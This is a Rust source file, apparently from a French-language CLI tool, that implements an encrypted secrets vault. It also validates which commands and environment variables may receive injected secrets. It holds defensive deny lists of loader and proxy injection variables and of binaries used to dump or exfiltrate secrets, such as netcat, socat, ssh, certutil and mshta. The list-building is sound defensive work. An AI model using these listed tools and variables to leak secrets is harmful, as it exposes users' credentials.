use std::borrow::Cow;
use std::collections::BTreeSet;

use chacha20poly1305::aead::{Aead, Payload};
use chacha20poly1305::{ChaCha20Poly1305, KeyInit, Nonce};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use zeroize::Zeroizing;

use crate::error::{MaloError, Result};
use crate::hex::{decode_hex, encode_lower};
use crate::sanitize::{
    is_dangerous_unicode, is_strict_printable_ascii, mask_secret_fingerprint, sanitize_log_field,
    strip_unsafe_display_chars,
};
use crate::ssh::RiskLevel;
use crate::time::now_rfc3339;

pub const VAULT_SCHEMA_VERSION: u32 = 1;
pub const MAX_VAULT_ENTRIES: usize = 256;
pub const MAX_SECRET_NAME_BYTES: usize = 64;
pub const MAX_SECRET_VALUE_BYTES: usize = 16_384;
pub const MAX_VAULT_DESC_BYTES: usize = 256;
pub const MAX_VAULT_FILE_BYTES: u64 = 4 * 1024 * 1024;
pub const MAX_EXEC_SECRETS: usize = 5;
pub const MAX_EXEC_ARGV_LEN: usize = 64;
pub const MAX_EXEC_ARG_BYTES: usize = 1_000;
pub const MAX_EXEC_TOTAL_CMD_BYTES: usize = 1_000;
const MAX_CIPHERTEXT_HEX_LEN: usize = (MAX_SECRET_VALUE_BYTES + 16) * 2;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SecretKind {
    ApiKey,
    Token,
    Password,
    Generic,
}

impl SecretKind {
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::ApiKey => "api_key",
            Self::Token => "token",
            Self::Password => "password",
            Self::Generic => "generic",
        }
    }

    #[must_use]
    pub const fn label_fr(self) -> &'static str {
        match self {
            Self::ApiKey => "Clé API",
            Self::Token => "Token",
            Self::Password => "Mot de passe",
            Self::Generic => "Identifiant",
        }
    }
}

/// Non-secret metadata exposed to `malo vault list` and `malo gui` (NEVER holds plaintext value).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SecretMetadata {
    pub name: String,
    pub kind: SecretKind,
    pub env_var_default: String,
    pub description: String,
    pub fingerprint: String,
    pub created_at: String,
    pub updated_at: String,
    pub use_count: u64,
}

/// Single AEAD-encrypted vault entry stored on disk (`ChaCha20-Poly1305` with AAD bound to
/// `(name, kind, env_var_default)`).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct EncryptedSecretEntry {
    pub name: String,
    pub kind: SecretKind,
    pub env_var_default: String,
    pub description: String,
    pub fingerprint: String,
    pub created_at: String,
    pub updated_at: String,
    pub use_count: u64,
    pub nonce_hex: String,
    pub ciphertext_hex: String,
}

impl EncryptedSecretEntry {
    #[must_use]
    pub fn metadata(&self) -> SecretMetadata {
        SecretMetadata {
            name: self.name.clone(),
            kind: self.kind,
            env_var_default: self.env_var_default.clone(),
            description: self.description.clone(),
            fingerprint: self.fingerprint.clone(),
            created_at: self.created_at.clone(),
            updated_at: self.updated_at.clone(),
            use_count: self.use_count,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct VaultFile {
    pub schema_version: u32,
    pub entries: Vec<EncryptedSecretEntry>,
}

impl Default for VaultFile {
    fn default() -> Self {
        Self {
            schema_version: VAULT_SCHEMA_VERSION,
            entries: Vec::new(),
        }
    }
}

fn is_valid_vault_fingerprint(fp: &str) -> bool {
    if fp == "redacted" {
        return true;
    }
    let hex_part = fp
        .strip_prefix("keyed:")
        .or_else(|| fp.strip_prefix("sha256:"));
    hex_part.is_some_and(|h| {
        h.len() == 12
            && h.bytes()
                .all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase())
    })
}

fn has_unsafe_text_chars(s: &str) -> bool {
    s.chars()
        .any(|c| c == '\u{001B}' || is_dangerous_unicode(c))
}

impl VaultFile {
    /// Parses and validates a serialized `VaultFile` JSON string (`deny_unknown_fields`).
    ///
    /// # Errors
    /// Returns an error if JSON is malformed, schema version mismatches, or any entry metadata is invalid.
    pub fn from_json_str(raw: &str) -> Result<Self> {
        let vault: Self = serde_json::from_str(raw)
            .map_err(|err| MaloError::Vault(format!("fichier coffre invalide : {err}")))?;
        vault.validate()?;
        Ok(vault)
    }

    /// Serializes the vault to pretty JSON (contains ONLY ciphertexts and metadata, never plaintext).
    ///
    /// # Errors
    /// Returns an error if validation or JSON serialization fails.
    pub fn to_json_string(&self) -> Result<String> {
        self.validate()?;
        let mut out =
            serde_json::to_string_pretty(self).map_err(|err| MaloError::Serialization {
                context: "coffre à secrets".to_owned(),
                detail: err.to_string(),
            })?;
        out.push('\n');
        Ok(out)
    }

    /// Validates schema version, bounds, unique names & nonces, fingerprints, and metadata hygiene.
    ///
    /// # Errors
    /// Returns an error if any invariant is violated.
    pub fn validate(&self) -> Result<()> {
        if self.schema_version != VAULT_SCHEMA_VERSION {
            return Err(MaloError::Vault(format!(
                "version de schéma coffre non prise en charge ({})",
                self.schema_version
            )));
        }
        if self.entries.len() > MAX_VAULT_ENTRIES {
            return Err(MaloError::Vault(format!(
                "nombre maximal de secrets dépassé ({MAX_VAULT_ENTRIES})"
            )));
        }
        let mut seen_names = BTreeSet::new();
        let mut seen_nonces = BTreeSet::new();
        for entry in &self.entries {
            validate_vault_entry(entry, &mut seen_names, &mut seen_nonces)?;
        }
        Ok(())
    }

    /// Encrypts and inserts or updates a secret entry using `ChaCha20-Poly1305` with AAD bound
    /// to `(name, kind, env_var_default)` and keyed fingerprint.
    ///
    /// # Errors
    /// Returns an error if inputs violate policy, vault is full, or AEAD encryption fails.
    #[allow(
        clippy::too_many_arguments,
        reason = "paramètres cryptographiques et métadonnées explicites pour l'insertion coffre"
    )]
    pub fn upsert_secret(
        &mut self,
        key: &[u8; 32],
        nonce: &[u8; 12],
        name: &str,
        kind: SecretKind,
        env_var_default: Option<&str>,
        description: &str,
        plaintext: &str,
    ) -> Result<SecretMetadata> {
        validate_secret_name(name)?;
        validate_secret_value(plaintext)?;
        let env_var = match env_var_default.map(str::trim).filter(|s| !s.is_empty()) {
            Some(v) => {
                validate_env_var_name(v)?;
                v.to_owned()
            }
            None => default_env_var_for_name(name)?,
        };
        let clean_desc = sanitize_log_field(description, MAX_VAULT_DESC_BYTES);
        let fingerprint = keyed_secret_fingerprint(key, name, plaintext);
        let (nonce_hex, ciphertext_hex) =
            encrypt_secret(key, nonce, name, kind, &env_var, plaintext)?;
        if self.entries.iter().any(|e| e.nonce_hex == nonce_hex) {
            return Err(MaloError::Vault(
                "collision de nonce AEAD refusée".to_owned(),
            ));
        }
        let now = now_rfc3339();

        if let Some(existing) = self.entries.iter_mut().find(|e| e.name == name) {
            existing.kind = kind;
            existing.env_var_default = env_var;
            existing.description = clean_desc;
            existing.fingerprint = fingerprint;
            existing.updated_at = now;
            existing.nonce_hex = nonce_hex;
            existing.ciphertext_hex = ciphertext_hex;
            return Ok(existing.metadata());
        }

        if self.entries.len() >= MAX_VAULT_ENTRIES {
            return Err(MaloError::Vault(format!(
                "coffre plein ({MAX_VAULT_ENTRIES} secrets maximum)"
            )));
        }
        let entry = EncryptedSecretEntry {
            name: name.to_owned(),
            kind,
            env_var_default: env_var,
            description: clean_desc,
            fingerprint,
            created_at: now.clone(),
            updated_at: now,
            use_count: 0,
            nonce_hex,
            ciphertext_hex,
        };
        let meta = entry.metadata();
        self.entries.push(entry);
        Ok(meta)
    }

    #[must_use]
    pub fn find(&self, name: &str) -> Option<&EncryptedSecretEntry> {
        self.entries.iter().find(|e| e.name == name)
    }

    #[must_use]
    pub fn list_metadata(&self) -> Vec<SecretMetadata> {
        self.entries
            .iter()
            .map(EncryptedSecretEntry::metadata)
            .collect()
    }

    pub fn remove(&mut self, name: &str) -> bool {
        if let Some(pos) = self.entries.iter().position(|e| e.name == name) {
            self.entries.remove(pos);
            true
        } else {
            false
        }
    }

    pub fn increment_use_count(&mut self, name: &str) {
        if let Some(entry) = self.entries.iter_mut().find(|e| e.name == name) {
            entry.use_count = entry.use_count.saturating_add(1);
            entry.updated_at = now_rfc3339();
        }
    }

    /// Decrypts a single named entry into a `Zeroizing<String>` (never logs or clones unnecessarily).
    ///
    /// # Errors
    /// Returns an error if the secret is missing or AEAD authentication fails.
    pub fn get_decrypted(&self, key: &[u8; 32], name: &str) -> Result<Zeroizing<String>> {
        let entry = self.find(name).ok_or_else(|| {
            MaloError::Vault(format!(
                "secret introuvable dans le coffre : '{}'",
                strip_unsafe_display_chars(name)
            ))
        })?;
        decrypt_secret(key, entry)
    }
}

fn validate_vault_entry<'a>(
    entry: &'a EncryptedSecretEntry,
    seen_names: &mut BTreeSet<&'a str>,
    seen_nonces: &mut BTreeSet<&'a str>,
) -> Result<()> {
    validate_secret_name(&entry.name)?;
    validate_env_var_name(&entry.env_var_default)?;
    let safe_name = strip_unsafe_display_chars(&entry.name);
    if !seen_names.insert(entry.name.as_str()) {
        return Err(MaloError::Vault(format!(
            "secret dupliqué dans le coffre : '{safe_name}'"
        )));
    }
    if !is_valid_vault_fingerprint(&entry.fingerprint) {
        return Err(MaloError::Vault(format!(
            "empreinte invalide pour '{safe_name}'"
        )));
    }
    if entry.description.len() > MAX_VAULT_DESC_BYTES
        || has_unsafe_text_chars(&entry.description)
        || entry.created_at.len() > 64
        || has_unsafe_text_chars(&entry.created_at)
        || entry.updated_at.len() > 64
        || has_unsafe_text_chars(&entry.updated_at)
    {
        return Err(MaloError::Vault(format!(
            "métadonnées invalides ou caractères cachés pour '{safe_name}'"
        )));
    }
    if entry.nonce_hex.len() != 24
        || entry.nonce_hex.bytes().any(|b| b.is_ascii_uppercase())
        || decode_hex(&entry.nonce_hex).is_none()
    {
        return Err(MaloError::Vault(format!(
            "nonce AEAD invalide pour '{safe_name}'"
        )));
    }
    if !seen_nonces.insert(entry.nonce_hex.as_str()) {
        return Err(MaloError::Vault(format!(
            "réutilisation de nonce AEAD détectée dans le coffre pour '{safe_name}'"
        )));
    }
    if entry.ciphertext_hex.len() < 32
        || entry.ciphertext_hex.len() > MAX_CIPHERTEXT_HEX_LEN
        || entry.ciphertext_hex.bytes().any(|b| b.is_ascii_uppercase())
        || decode_hex(&entry.ciphertext_hex).is_none()
    {
        return Err(MaloError::Vault(format!(
            "ciphertext AEAD invalide pour '{safe_name}'"
        )));
    }
    Ok(())
}

fn aad_for_secret(name: &str, kind: SecretKind, env_var_default: &str) -> Result<Vec<u8>> {
    if name.contains('\0') || env_var_default.contains('\0') {
        return Err(MaloError::Vault(
            "octet NUL interdit dans les métadonnées AAD du coffre".to_owned(),
        ));
    }
    Ok(format!(
        "malo-vault-v{VAULT_SCHEMA_VERSION}:{name}\0{}\0{env_var_default}",
        kind.as_str()
    )
    .into_bytes())
}

/// Computes a keyed truncated SHA-256 fingerprint preventing offline brute-force of short passwords
/// from `vault.enc.json` or `audit.jsonl` alone.
#[must_use]
pub fn keyed_secret_fingerprint(key: &[u8; 32], name: &str, plaintext: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(key);
    hasher.update(b"\0malo-fp-v1\0");
    hasher.update(name.as_bytes());
    hasher.update(b"\0");
    hasher.update(plaintext.as_bytes());
    let digest = hasher.finalize();
    let full = encode_lower(digest.as_slice());
    let short = full.get(..12).unwrap_or(&full);
    format!("keyed:{short}")
}

/// Computes a safe audit fingerprint when no vault key is loaded (e.g. `UseOnce`): returns
/// `"redacted"` for secrets under 12 bytes to avoid offline cracking.
#[must_use]
pub fn unkeyed_secret_fingerprint(plaintext: &str) -> String {
    mask_secret_fingerprint(plaintext)
}

/// Encrypts `plaintext` with `ChaCha20-Poly1305` and AAD bound to `(name, kind, env_var_default)`.
///
/// # Errors
/// Returns an error if encryption fails.
pub fn encrypt_secret(
    key: &[u8; 32],
    nonce_bytes: &[u8; 12],
    name: &str,
    kind: SecretKind,
    env_var_default: &str,
    plaintext: &str,
) -> Result<(String, String)> {
    let cipher = ChaCha20Poly1305::new(key.into());
    let nonce = Nonce::from_slice(nonce_bytes);
    let aad = aad_for_secret(name, kind, env_var_default)?;
    let ciphertext = cipher
        .encrypt(
            nonce,
            Payload {
                msg: plaintext.as_bytes(),
                aad: &aad,
            },
        )
        .map_err(|_| MaloError::Vault("échec chiffrement AEAD ChaCha20-Poly1305".to_owned()))?;
    Ok((encode_lower(nonce_bytes), encode_lower(&ciphertext)))
}

/// Decrypts an `EncryptedSecretEntry` verifying its Poly1305 tag and AAD bound to
/// `(entry.name, entry.kind, entry.env_var_default)`.
///
/// # Errors
/// Returns an error if hex decoding, AEAD tag verification, or UTF-8 validation fails.
pub fn decrypt_secret(key: &[u8; 32], entry: &EncryptedSecretEntry) -> Result<Zeroizing<String>> {
    let nonce_vec = decode_hex(&entry.nonce_hex)
        .filter(|b| b.len() == 12)
        .ok_or_else(|| MaloError::Vault("nonce AEAD corrompu".to_owned()))?;
    let ct = decode_hex(&entry.ciphertext_hex)
        .ok_or_else(|| MaloError::Vault("ciphertext AEAD corrompu".to_owned()))?;
    let cipher = ChaCha20Poly1305::new(key.into());
    let nonce = Nonce::from_slice(&nonce_vec);
    let aad = aad_for_secret(&entry.name, entry.kind, &entry.env_var_default)?;
    let plain_bytes = Zeroizing::new(
        cipher
            .decrypt(
                nonce,
                Payload {
                    msg: &ct,
                    aad: &aad,
                },
            )
            .map_err(|_| {
                MaloError::Vault(format!(
                    "échec d'authentification AEAD pour '{}' (clé incorrecte ou coffre altéré)",
                    strip_unsafe_display_chars(&entry.name)
                ))
            })?,
    );
    let plain_str = std::str::from_utf8(&plain_bytes)
        .map_err(|_| MaloError::Vault("contenu déchiffré non UTF-8".to_owned()))?;
    Ok(Zeroizing::new(plain_str.to_owned()))
}

/// Validates a secret identifier (`[A-Za-z0-9._-]`, 1..=64 chars, no leading `-`/`.` or `..`).
///
/// # Errors
/// Returns an error if the name violates naming rules.
pub fn validate_secret_name(name: &str) -> Result<()> {
    if name.is_empty() || name.len() > MAX_SECRET_NAME_BYTES {
        return Err(MaloError::Vault(format!(
            "nom de secret invalide : longueur attendue 1..={MAX_SECRET_NAME_BYTES}"
        )));
    }
    let valid = name
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.'));
    if !valid || name.starts_with(['-', '.']) || name.ends_with('.') || name.contains("..") {
        return Err(MaloError::Vault(format!(
            "nom de secret invalide '{}' : caractères [A-Za-z0-9._-] uniquement, sans '-' ou '.' initial ni '..'",
            strip_unsafe_display_chars(name)
        )));
    }
    Ok(())
}

/// Validates a secret value (non-empty, bounded to 16 KiB, zero NUL bytes).
///
/// # Errors
/// Returns an error if empty, oversized, or containing NUL.
pub fn validate_secret_value(val: &str) -> Result<()> {
    if val.trim().is_empty() {
        return Err(MaloError::Vault(
            "valeur de secret vide ou composée uniquement d'espaces refusée".to_owned(),
        ));
    }
    if val.len() > MAX_SECRET_VALUE_BYTES {
        return Err(MaloError::Vault(format!(
            "valeur de secret trop volumineuse (> {MAX_SECRET_VALUE_BYTES} octets)"
        )));
    }
    if val.contains('\0') {
        return Err(MaloError::Vault(
            "octet NUL interdit dans la valeur d'un secret".to_owned(),
        ));
    }
    Ok(())
}

const BLOCKED_ENV_EXACT: &[&str] = &[
    "PATH",
    "IFS",
    "ENV",
    "BASH_ENV",
    "PROMPT_COMMAND",
    "PS4",
    "SHELLOPTS",
    "BASHOPTS",
    "NODE_OPTIONS",
    "NODE_EXTRA_CA_CERTS",
    "NODE_PATH",
    "NODE_REPL_EXTERNAL_MODULE",
    "PERL5OPT",
    "PERL5LIB",
    "PERLLIB",
    "RUBYOPT",
    "RUBYLIB",
    "PHP_INI_SCAN_DIR",
    "PHPRC",
    "PHP_INI_DIR",
    "JAVA_TOOL_OPTIONS",
    "_JAVA_OPTIONS",
    "JDK_JAVA_OPTIONS",
    "GCONV_PATH",
    "GLIBC_TUNABLES",
    "LOCPATH",
    "NLSPATH",
    "HOSTALIASES",
    "TZDIR",
    "RUSTC_WRAPPER",
    "RUSTFLAGS",
    "RUSTDOCFLAGS",
    "GOFLAGS",
    "GOENV",
    "GOPATH",
    "GOCACHE",
    "CC",
    "CXX",
    "CFLAGS",
    "LDFLAGS",
    "MAKEFLAGS",
    "GNUMAKEFLAGS",
    "GIT_SSH",
    "GIT_SSH_COMMAND",
    "GIT_EXEC_PATH",
    "GIT_TEMPLATE_DIR",
    "GIT_ASKPASS",
    "GIT_PAGER",
    "GIT_EDITOR",
    "GIT_EXTERNAL_DIFF",
    "GIT_PROXY_COMMAND",
    "GIT_SEQUENCE_EDITOR",
    "GIT_UPLOAD_PACK",
    "GIT_RECEIVE_PACK",
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_CONFIG",
    "GIT_COMMON_DIR",
    "GIT_INDEX_FILE",
    "GIT_OBJECT_DIRECTORY",
    "GH_CONFIG_DIR",
    "GH_EDITOR",
    "GH_PAGER",
    "GH_BROWSER",
    "GH_HOST",
    "GH_DEBUG",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
    "NO_PROXY",
    "SSLKEYLOGFILE",
    "CURL_HOME",
    "NETRC",
    "CURL_CA_BUNDLE",
    "SSL_CERT_FILE",
    "SSL_CERT_DIR",
    "REQUESTS_CA_BUNDLE",
    "DOCKER_HOST",
    "DOCKER_CONFIG",
    "KUBECONFIG",
    "PAGER",
    "EDITOR",
    "VISUAL",
    "SSH_ASKPASS",
    "SUDO_ASKPASS",
    "HOME",
    "USER",
    "LOGNAME",
    "SHELL",
    "TERM",
    "TMPDIR",
    "TEMP",
    "TMP",
    "ZDOTDIR",
    "DISPLAY",
    "WAYLAND_DISPLAY",
    "XAUTHORITY",
    "COMSPEC",
    "PATHEXT",
    "SYSTEMROOT",
    "WINDIR",
];

const BLOCKED_ENV_PREFIXES: &[&str] = &[
    "LD_",
    "DYLD_",
    "PYTHON",
    "CARGO_",
    "GIT_CONFIG_",
    "GIT_TRACE",
    "GIT_SSL_",
    "OPENSSL_",
    "CURL_",
    "XDG_",
    "DBUS_",
    "MALO_",
];

/// Validates a target environment variable name (`[A-Z_][A-Z0-9_]*`, blocking loader/shell/proxy/tool injection).
///
/// # Errors
/// Returns an error if the syntax is invalid or the variable is security-sensitive.
pub fn validate_env_var_name(var: &str) -> Result<()> {
    if var.is_empty() || var.len() > MAX_SECRET_NAME_BYTES {
        return Err(MaloError::Vault(format!(
            "nom de variable d'environnement invalide : longueur attendue 1..={MAX_SECRET_NAME_BYTES}"
        )));
    }
    let mut bytes = var.bytes();
    let first_ok = bytes
        .next()
        .is_some_and(|b| b.is_ascii_uppercase() || b == b'_');
    let rest_ok = bytes.all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_');
    if !first_ok || !rest_ok {
        return Err(MaloError::Vault(format!(
            "variable d'environnement invalide '{}' : format [A-Z_][A-Z0-9_]* requis",
            strip_unsafe_display_chars(var)
        )));
    }
    if BLOCKED_ENV_EXACT.contains(&var) || BLOCKED_ENV_PREFIXES.iter().any(|p| var.starts_with(p)) {
        return Err(MaloError::Vault(format!(
            "variable d'environnement système/dangereuse interdite : '{var}'"
        )));
    }
    Ok(())
}

/// Derives a safe default environment variable name from a validated secret name
/// (e.g. `openai-api-key` -> `OPENAI_API_KEY`, prefixing `SECRET_` if needed).
///
/// # Errors
/// Returns an error if `name` is invalid or resulting variable cannot be validated.
pub fn default_env_var_for_name(name: &str) -> Result<String> {
    validate_secret_name(name)?;
    let mut candidate = String::with_capacity(name.len());
    for ch in name.chars() {
        if ch.is_ascii_alphanumeric() {
            candidate.push(ch.to_ascii_uppercase());
        } else {
            candidate.push('_');
        }
    }
    if candidate.starts_with(|c: char| c.is_ascii_digit())
        || validate_env_var_name(&candidate).is_err()
    {
        candidate = format!("SECRET_{candidate}");
        candidate.truncate(MAX_SECRET_NAME_BYTES);
    }
    validate_env_var_name(&candidate)?;
    Ok(candidate)
}

const BLOCKED_SCRIPT_EXTENSIONS: &[&str] = &[
    ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".wsh", ".hta", ".scr", ".pif",
    ".msc",
];

const BLOCKED_VAULT_BINARIES: &[&str] = &[
    // Shells, launchers & execution wrappers
    "sh",
    "bash",
    "zsh",
    "dash",
    "ash",
    "fish",
    "ksh",
    "csh",
    "tcsh",
    "pwsh",
    "powershell",
    "cmd",
    "wsl",
    "busybox",
    "expect",
    "osascript",
    "xargs",
    "parallel",
    "nohup",
    "setsid",
    "timeout",
    "nice",
    "ionice",
    "stdbuf",
    "watch",
    "time",
    "script",
    "flock",
    "chrt",
    "taskset",
    "unshare",
    "nsenter",
    "bwrap",
    "chroot",
    "exec",
    "command",
    "builtin",
    "find",
    "tar",
    "make",
    "gcc",
    "g++",
    "cc",
    "c++",
    "clang",
    "clang++",
    "rustc",
    "cargo",
    "go",
    "grep",
    "egrep",
    "fgrep",
    "rg",
    "cp",
    "ln",
    "install",
    "mv",
    "vim",
    "nvim",
    "vi",
    "ed",
    "nano",
    "sqlite3",
    // Env dumpers, structured dumpers, text & clipboard tools
    "env",
    "printenv",
    "set",
    "export",
    "declare",
    "typeset",
    "echo",
    "printf",
    "cat",
    "head",
    "tail",
    "less",
    "more",
    "od",
    "xxd",
    "hexdump",
    "strings",
    "base64",
    "base32",
    "basenc",
    "uuencode",
    "uudecode",
    "awk",
    "gawk",
    "mawk",
    "nawk",
    "sed",
    "perl",
    "ruby",
    "lua",
    "luajit",
    "tclsh",
    "tr",
    "cut",
    "rev",
    "dd",
    "tee",
    "jq",
    "yq",
    "openssl",
    "gpg",
    "gpg2",
    "clip",
    "pbcopy",
    "xclip",
    "xsel",
    "wl-copy",
    // Debuggers, privilege elevation, raw sockets, remote shells, Windows LOLBins
    "gdb",
    "strace",
    "ltrace",
    "lldb",
    "sudo",
    "su",
    "doas",
    "pkexec",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "ssh",
    "sshm",
    "scp",
    "sftp",
    "rsync",
    "cscript",
    "wscript",
    "mshta",
    "certutil",
    "rundll32",
    "regsvr32",
    "findstr",
];

fn normalize_binary_basename(raw: &str) -> Result<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.starts_with('-') {
        return Err(MaloError::Vault(
            "exécutable invalide (vide ou préfixé par '-')".to_owned(),
        ));
    }
    let cleaned = strip_unsafe_display_chars(trimmed);
    let after_slash = cleaned.rsplit(['/', '\\', ':']).next().unwrap_or(&cleaned);
    let lower = after_slash
        .trim_end_matches(['.', ' '])
        .to_ascii_lowercase();
    if BLOCKED_SCRIPT_EXTENSIONS
        .iter()
        .any(|ext| lower.ends_with(ext))
    {
        return Err(MaloError::Vault(format!(
            "script/lanceur '{lower}' interdit avec injection de secrets"
        )));
    }
    let stripped = lower
        .strip_suffix(".exe")
        .or_else(|| lower.strip_suffix(".com"))
        .unwrap_or(&lower);
    if stripped.trim().is_empty() {
        return Err(MaloError::Vault(
            "exécutable invalide (nom normalisé vide)".to_owned(),
        ));
    }
    Ok(stripped.to_owned())
}

fn is_versioned_prefix(base: &str, prefix: &str) -> bool {
    base.strip_prefix(prefix).is_some_and(|rest| {
        !rest.is_empty() && rest.bytes().all(|b| b.is_ascii_digit() || b == b'.')
    })
}

fn is_blocked_versioned_binary(base: &str) -> bool {
    const VERSIONED_BLOCKED: &[&str] = &[
        "bash",
        "zsh",
        "ksh",
        "pwsh",
        "powershell",
        "perl",
        "ruby",
        "lua",
        "luajit",
        "awk",
        "gawk",
        "mawk",
        "nawk",
        "expect",
        "tclsh",
    ];
    VERSIONED_BLOCKED
        .iter()
        .any(|prefix| is_versioned_prefix(base, prefix))
}

fn is_python_base(base: &str) -> bool {
    let trimmed = base.trim_end_matches(['t', 'd']);
    matches!(trimmed, "python" | "py" | "pythonw" | "pypy" | "ipython")
        || is_versioned_prefix(trimmed, "python")
        || is_versioned_prefix(trimmed, "py")
        || is_versioned_prefix(trimmed, "pythonw")
        || is_versioned_prefix(trimmed, "pypy")
        || is_versioned_prefix(trimmed, "ipython")
}

fn is_js_runtime_base(base: &str) -> bool {
    matches!(base, "node" | "nodejs" | "deno" | "bun")
        || is_versioned_prefix(base, "node")
        || is_versioned_prefix(base, "nodejs")
}

fn is_php_base(base: &str) -> bool {
    base == "php" || is_versioned_prefix(base, "php")
}

fn short_flag_cluster_has_any(arg: &str, forbidden: &[u8]) -> bool {
    arg.strip_prefix('-')
        .filter(|rest| !rest.is_empty() && !rest.starts_with('-'))
        .is_some_and(|cluster| cluster.bytes().any(|b| forbidden.contains(&b)))
}

fn is_dynamic_loader_binary(base: &str) -> bool {
    base.starts_with("ld-linux")
        || base.starts_with("ld-musl")
        || base.starts_with("ld.so")
        || (base.starts_with("ld-") && base.contains(".so"))
}

fn is_blocked_compiler_binary(base: &str) -> bool {
    base.ends_with("-gcc")
        || base.contains("-gcc-")
        || base.ends_with("-g++")
        || base.contains("-g++-")
        || base.starts_with("gcc-")
        || base.starts_with("g++-")
        || base.starts_with("clang")
        || is_versioned_prefix(base, "gcc")
        || is_versioned_prefix(base, "g++")
        || is_versioned_prefix(base, "go")
}

/// Validates a single binary name or canonical path against the anti-exfiltration blocklist
/// (normalizing `.exe`/`.com` and rejecting Windows script wrappers, dynamic loaders, compilers,
/// and versioned interpreters).
///
/// # Errors
/// Returns `MaloError::Vault` if the binary is forbidden.
pub fn validate_vault_exec_binary_name(raw_bin: &str) -> Result<String> {
    let base = normalize_binary_basename(raw_bin)?;
    if BLOCKED_VAULT_BINARIES.contains(&base.as_str())
        || is_blocked_versioned_binary(&base)
        || is_blocked_compiler_binary(&base)
        || is_dynamic_loader_binary(&base)
    {
        return Err(MaloError::Vault(format!(
            "exécutable '{base}' interdit avec injection de secrets (risque d'exfiltration directe)"
        )));
    }
    Ok(base)
}

/// Unambiguously formats an `argv` slice for display in pop-ups (quotes args containing spaces/quotes)
/// after stripping ANSI escapes, bidi overrides, and control/line-break characters.
#[must_use]
pub fn format_command_preview(argv: &[String]) -> String {
    let mut parts = Vec::with_capacity(argv.len());
    for arg in argv {
        let cleaned = strip_unsafe_display_chars(arg);
        if cleaned.is_empty()
            || cleaned
                .bytes()
                .any(|b| b.is_ascii_whitespace() || matches!(b, b'\'' | b'"' | b'\\'))
        {
            let escaped = cleaned.replace('\\', "\\\\").replace('"', "\\\"");
            parts.push(format!("\"{escaped}\""));
        } else {
            parts.push(cleaned);
        }
    }
    parts.join(" ")
}

fn validate_interpreter_args(base: &str, rest: &[String]) -> Result<()> {
    if is_python_base(base) {
        if rest.is_empty() {
            return Err(MaloError::Vault(format!(
                "interpréteur interactif '{base}' sans script explicite interdit"
            )));
        }
        // Only inspect interpreter flags BEFORE the first positional script path so benign app
        // flags (`python3 app.py -c staging.yaml`) are not falsely rejected.
        let mut skip_next = false;
        for arg in rest {
            if skip_next {
                skip_next = false;
                continue;
            }
            if arg == "--" {
                break;
            }
            if !arg.starts_with('-') {
                break;
            }
            if arg == "-"
                || arg == "--command"
                || arg.starts_with("--command=")
                || short_flag_cluster_has_any(arg, b"cmi")
            {
                return Err(MaloError::Vault(format!(
                    "drapeau/mode inline '{arg}' sur '{base}' interdit avec injection de secrets"
                )));
            }
            // Consume the separate argument of value-taking Python CLI options so it is not
            // mistaken for the positional script path (which would stop flag scanning early).
            if arg == "--check-hash-based-pycs" || python_short_cluster_takes_next_arg(arg) {
                skip_next = true;
            }
        }
    } else if is_js_runtime_base(base) {
        return validate_js_runtime_args(base, rest);
    } else if is_php_base(base) {
        if rest.is_empty() {
            return Err(MaloError::Vault(format!(
                "interpréteur interactif '{base}' sans script explicite interdit"
            )));
        }
        let mut skip_next = false;
        for arg in rest {
            if skip_next {
                skip_next = false;
                continue;
            }
            if arg == "--" {
                break;
            }
            if !arg.starts_with('-') {
                break;
            }
            if matches!(
                arg.as_str(),
                "-" | "--run"
                    | "--interactive"
                    | "--define"
                    | "--php-ini"
                    | "--process-begin"
                    | "--process-code"
                    | "--process-file"
                    | "--process-end"
            ) || arg.starts_with("--run=")
                || arg.starts_with("--define=")
                || arg.starts_with("--php-ini=")
                || arg.starts_with("--process-")
                || short_flag_cluster_has_any(arg, b"crBREFaSd")
            {
                return Err(MaloError::Vault(format!(
                    "mode inline/option '{arg}' sur '{base}' interdit avec injection de secrets"
                )));
            }
            // Consume the separate argument of value-taking PHP CLI options so it is not
            // mistaken for the positional script path (which would stop flag scanning early).
            if PHP_VALUE_TAKING_LONG_FLAGS.contains(&arg.as_str())
                || php_short_cluster_takes_next_arg(arg)
            {
                skip_next = true;
            }
        }
    }
    Ok(())
}

fn python_short_cluster_takes_next_arg(arg: &str) -> bool {
    let Some(cluster) = arg
        .strip_prefix('-')
        .filter(|rest| !rest.is_empty() && !rest.starts_with('-'))
    else {
        return false;
    };
    let bytes = cluster.as_bytes();
    for (idx, &b) in bytes.iter().enumerate() {
        if matches!(b, b'W' | b'X') {
            return idx.checked_add(1) == Some(bytes.len());
        }
    }
    false
}

const PHP_VALUE_TAKING_LONG_FLAGS: &[&str] = &[
    "--docroot",
    "--zend-extension",
    "--file",
    "--rf",
    "--rfunction",
    "--rc",
    "--rclass",
    "--re",
    "--rextension",
    "--rz",
    "--rzendextension",
    "--ri",
    "--rextinfo",
];

fn php_short_cluster_takes_next_arg(arg: &str) -> bool {
    let Some(cluster) = arg
        .strip_prefix('-')
        .filter(|rest| !rest.is_empty() && !rest.starts_with('-'))
    else {
        return false;
    };
    let bytes = cluster.as_bytes();
    for (idx, &b) in bytes.iter().enumerate() {
        if matches!(b, b't' | b'z' | b'f') {
            return idx.checked_add(1) == Some(bytes.len());
        }
    }
    false
}

const JS_VALUE_TAKING_FLAGS: &[&str] = &[
    "-C",
    "--conditions",
    "--input-type",
    "--title",
